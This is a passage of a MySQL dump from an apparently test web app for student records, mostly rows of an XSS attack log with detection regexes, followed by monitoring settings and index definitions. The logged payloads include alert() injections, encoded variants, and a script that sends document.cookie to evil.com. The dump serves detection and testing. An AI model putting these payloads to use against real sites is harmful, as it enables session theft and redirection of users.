(24, 'SCRIPT_INJECTION', 'CRITICAL', '/javascript:.*alert/i', 'javascript:alert(\"XSS\")', 'payload_2', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', 'jaNDkTO22oVw-qgEmynzjQV,So6iKwx6ieoPEuGoEiYZ1b-N', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 21:03:49', 1, 0),
(25, 'EVENT_HANDLER', 'CRITICAL', '/on\\w+\\s*=.*alert/i', '<img src=x onerror=alert(\"XSS\")>', 'payload_3', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', 'jaNDkTO22oVw-qgEmynzjQV,So6iKwx6ieoPEuGoEiYZ1b-N', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 21:03:49', 1, 0),
(26, 'EVENT_HANDLER', 'CRITICAL', '/on\\w+\\s*=.*alert/i', '<div onmouseover=alert(\"XSS\")>Hover me</div>', 'payload_4', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', 'jaNDkTO22oVw-qgEmynzjQV,So6iKwx6ieoPEuGoEiYZ1b-N', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 21:03:49', 1, 0),
(27, 'EVENT_HANDLER', 'CRITICAL', '/on\\w+\\s*=.*alert/i', '<body onload=alert(\"XSS\")>', 'payload_5', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', 'jaNDkTO22oVw-qgEmynzjQV,So6iKwx6ieoPEuGoEiYZ1b-N', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 21:03:49', 1, 0),
(28, 'SCRIPT_INJECTION', 'CRITICAL', '/<script[^>]*>.*alert.*<\\/script>/is', '%3Cscript%3Ealert%28%22XSS%22%29%3C%2Fscript%3E', 'payload_6', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', 'jaNDkTO22oVw-qgEmynzjQV,So6iKwx6ieoPEuGoEiYZ1b-N', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 21:03:49', 1, 0),
(29, 'SCRIPT_INJECTION', 'CRITICAL', '/<script[^>]*>.*alert.*<\\/script>/is', '&lt;script&gt;alert(\"XSS\")&lt;/script&gt;', 'payload_7', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', 'jaNDkTO22oVw-qgEmynzjQV,So6iKwx6ieoPEuGoEiYZ1b-N', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 21:03:49', 1, 0),
(30, 'SCRIPT_INJECTION', 'CRITICAL', '/<script[^>]*>.*alert.*<\\/script>/is', '&#60;script&#62;alert(\"XSS\")&#60;/script&#62;', 'payload_8', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', 'jaNDkTO22oVw-qgEmynzjQV,So6iKwx6ieoPEuGoEiYZ1b-N', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 21:03:49', 1, 0),
(31, 'SCRIPT_INJECTION', 'CRITICAL', '/javascript:.*alert/i', '<style>body{background:url(\"javascript:alert(\'XSS\')\")}</style>', 'payload_9', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', 'jaNDkTO22oVw-qgEmynzjQV,So6iKwx6ieoPEuGoEiYZ1b-N', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 21:03:49', 1, 0),
(32, 'SCRIPT_INJECTION', 'CRITICAL', '/javascript:.*alert/i', '<div style=\"background:url(javascript:alert(\'XSS\'))\">', 'payload_10', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', 'jaNDkTO22oVw-qgEmynzjQV,So6iKwx6ieoPEuGoEiYZ1b-N', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 21:03:49', 1, 0),
(33, 'EVENT_HANDLER', 'CRITICAL', '/on\\w+\\s*=.*alert/i', '<svg onload=alert(\"XSS\")>', 'payload_11', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', 'jaNDkTO22oVw-qgEmynzjQV,So6iKwx6ieoPEuGoEiYZ1b-N', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 21:03:49', 1, 0),
(34, 'SCRIPT_INJECTION', 'CRITICAL', '/<script[^>]*>.*alert.*<\\/script>/is', '<svg><script>alert(\"XSS\")</script></svg>', 'payload_12', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', 'jaNDkTO22oVw-qgEmynzjQV,So6iKwx6ieoPEuGoEiYZ1b-N', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 21:03:49', 1, 0),
(35, 'SCRIPT_INJECTION', 'CRITICAL', '/<script[^>]*>.*alert.*<\\/script>/is', '<iframe src=\"data:text/html,<script>alert(\'XSS\')</script>\">', 'payload_13', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', 'jaNDkTO22oVw-qgEmynzjQV,So6iKwx6ieoPEuGoEiYZ1b-N', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 21:03:49', 1, 0),
(36, 'COOKIE_THEFT', 'CRITICAL', '/document\\.cookie/i', '<script>document.location=\"http://evil.com/steal.php?cookie=\"+document.cookie</script>', 'payload_14', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', 'jaNDkTO22oVw-qgEmynzjQV,So6iKwx6ieoPEuGoEiYZ1b-N', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 21:03:49', 1, 0),
(37, 'GENERIC_XSS', 'CRITICAL', '/window\\.location/i', '<script>window.location=\"http://evil.com\"</script>', 'payload_15', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', 'jaNDkTO22oVw-qgEmynzjQV,So6iKwx6ieoPEuGoEiYZ1b-N', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 21:03:49', 1, 0),
(38, 'GENERIC_XSS', 'MEDIUM', '/<form[^>]*>/i | /<input[^>]*>/i', '<form action=\"http://evil.com\"><input type=\"submit\" value=\"Click me\"></form>', 'payload_16', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', 'jaNDkTO22oVw-qgEmynzjQV,So6iKwx6ieoPEuGoEiYZ1b-N', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 21:03:49', 1, 0),
(39, 'SCRIPT_INJECTION', 'CRITICAL', '/<script[^>]*>.*alert.*<\\/script>/is', 'PHNjcmlwdD5hbGVydCgiWFNTIik8L3NjcmlwdD4=', 'payload_17', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', 'jaNDkTO22oVw-qgEmynzjQV,So6iKwx6ieoPEuGoEiYZ1b-N', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 21:03:50', 1, 0),
(40, 'SCRIPT_INJECTION', 'CRITICAL', '/<script[^>]*>.*alert.*<\\/script>/is', '<ScRiPt>alert(\"XSS\")</ScRiPt>', 'payload_18', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', 'jaNDkTO22oVw-qgEmynzjQV,So6iKwx6ieoPEuGoEiYZ1b-N', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 21:03:50', 1, 0),
(41, 'SCRIPT_INJECTION', 'CRITICAL', '/<script[^>]*>.*alert.*<\\/script>/is', '<script>alert(\"XSS\")\0</script>', 'payload_19', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', 'jaNDkTO22oVw-qgEmynzjQV,So6iKwx6ieoPEuGoEiYZ1b-N', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 21:03:50', 1, 0),
(42, 'SCRIPT_INJECTION', 'CRITICAL', '/<script[^>]*>.*alert.*<\\/script>/is', '%3Cscript%3Ealert%28%22XSS%22%29%3C%2Fscript%3E', 'payload_20', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', 'jaNDkTO22oVw-qgEmynzjQV,So6iKwx6ieoPEuGoEiYZ1b-N', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 21:03:50', 1, 0);

-- --------------------------------------------------------

--
-- Table structure for table `xss_monitoring_settings`
--

CREATE TABLE `xss_monitoring_settings` (
  `id` int(11) NOT NULL,
  `setting_name` varchar(100) NOT NULL,
  `setting_value` text NOT NULL,
  `description` text DEFAULT NULL,
  `updated_at` timestamp NOT NULL DEFAULT current_timestamp() ON UPDATE current_timestamp()
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4 COLLATE=utf8mb4_general_ci;

--
-- Dumping data for table `xss_monitoring_settings`
--

INSERT INTO `xss_monitoring_settings` (`id`, `setting_name`, `setting_value`, `description`, `updated_at`) VALUES
(1, 'auto_scan_enabled', '1', 'Enable automatic XSS scanning on all requests', '2025-09-04 20:41:48'),
(2, 'auto_block_critical', '1', 'Automatically block requests with critical XSS attempts', '2025-09-04 20:41:48'),
(3, 'alert_threshold', '5', 'Number of attacks before sending alert', '2025-09-04 20:41:48'),
(4, 'cleanup_days', '30', 'Days to keep XSS logs before cleanup', '2025-09-04 20:41:48'),
(5, 'whitelist_ips', '', 'Comma-separated list of whitelisted IP addresses', '2025-09-04 20:41:48'),
(6, 'notification_email', '', 'Email address for security notifications', '2025-09-04 20:41:48');

--
-- Indexes for dumped tables
--

--
-- Indexes for table `admin`
--
ALTER TABLE `admin`
  ADD PRIMARY KEY (`id`),
  ADD UNIQUE KEY `username` (`username`);

--
-- Indexes for table `blocked_ips`
--
ALTER TABLE `blocked_ips`
  ADD PRIMARY KEY (`id`),
  ADD UNIQUE KEY `ip_address` (`ip_address`),
  ADD KEY `idx_ip` (`ip_address`),
  ADD KEY `idx_blocked_until` (`blocked_until`),
  ADD KEY `idx_active` (`is_active`);

--
-- Indexes for table `login_logs`
--
ALTER TABLE `login_logs`
  ADD PRIMARY KEY (`id`),
  ADD KEY `idx_user` (`user_id`,`user_type`),
  ADD KEY `idx_status` (`login_status`),
  ADD KEY `idx_created` (`created_at`);

--
-- Indexes for table `mahasiswa`
--
ALTER TABLE `mahasiswa`
  ADD PRIMARY KEY (`nim`),
  ADD UNIQUE KEY `email` (`email`);

--
-- Indexes for table `rate_limiting`
--
ALTER TABLE `rate_limiting`
  ADD PRIMARY KEY (`id`),
  ADD KEY `idx_ip` (`ip_address`),
  ADD KEY `idx_last_attempt` (`last_attempt`);

--
-- Indexes for table `transkrip`
--
ALTER TABLE `transkrip`
  ADD PRIMARY KEY (`id`),
  ADD KEY `idx_nim` (`nim`);

--
-- Indexes for table `two_factor_access_tokens`
--
ALTER TABLE `two_factor_access_tokens`
  ADD PRIMARY KEY (`id`),
  ADD UNIQUE KEY `access_token` (`access_token`),
  ADD KEY `idx_token` (`access_token`),
  ADD KEY `idx_user` (`user_id`,`user_type`),
  ADD KEY `idx_session` (`session_id`),
  ADD KEY `idx_expires` (`expires_at`),
  ADD KEY `idx_active` (`is_active`);

--
-- Indexes for table `user_sessions`
--
ALTER TABLE `user_sessions`
  ADD PRIMARY KEY (`id`),
  ADD KEY `idx_user` (`user_id`,`user_type`),
  ADD KEY `idx_expires` (`expires_at`),
  ADD KEY `idx_last_activity` (`last_activity`);

--
-- Indexes for table `xss_attack_logs`
--
ALTER TABLE `xss_attack_logs`
  ADD PRIMARY KEY (`id`),
